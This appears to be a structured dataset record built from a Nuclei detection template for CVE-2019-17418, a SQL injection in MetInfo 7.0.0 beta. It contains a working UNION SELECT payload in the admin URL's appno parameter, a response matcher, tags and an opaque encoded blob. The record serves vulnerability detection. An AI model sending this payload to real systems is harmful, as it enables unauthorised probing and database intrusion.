# Slot: df5432ee7f13aafc
## Domain
security/nuclei/high

## Invariant
MetInfo 7.0.0 beta - SQL Injection

## Context
tags: cve, cve2019, metinfo, sqli, vuln
cwe: CWE-89
provenance: nuclei-templates/http/cves/2019/CVE-2019-17418.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/admin/?n=language&c=language_general&a=doSearchParameter&editor=cn&word=search&appno=0+union+select+98989*443131,1--+&site=admin']

## Gate
- word part=body values=['43865094559'] cond=or
- status part=body values=[200] cond=or

## Embedding
4uL9/xsBB/rz9wT8FQ75APn9C/YKCgXr7xIE/fvKDfn6+QIB/fn4DQgE5g348/kBDQkC8e0PDOoRBgAOEAjHHOsVB+b3B////RURBAPyCv8GBgTtAAD8ESQA/u0W+vUQCvHqf+4V6AUPCAXTD//9+h7p+u4L+Oz9Ae4EDBgSEhz/CQwG6/4IAf7/CvLv7v/x6ivnEeLo9R7gDOEWGAnxCe7v6SX90/ATABEA9f7k+gIIAgQTAAb1HAD47/oPB+ry8QEI+AQD/fQsAe0Q+Pf04Qn5/hsVCOD+7QYOAvES8YQH9fHW9/kE+xUNKgPX/AAW9Pb9A/Ps9Q0ILAX97xcTDO4U8fse+QT+7/zoHe8D7BQQ9xwIGg376P4FByT28v0A+BbeHPzfL+3yCwTz9wYIBQEJB/YwAhQj7/P79+YR+p8HHQ0F8RvZ2uoDC/IEBQ8W8gn0+wsuJfMZBxcDGu4AFAYeCP0D9PjpI/EV/90H/BH8/hUHCREDE/76AhP6/CDi

## Metadata
- source: marked
- severity: high
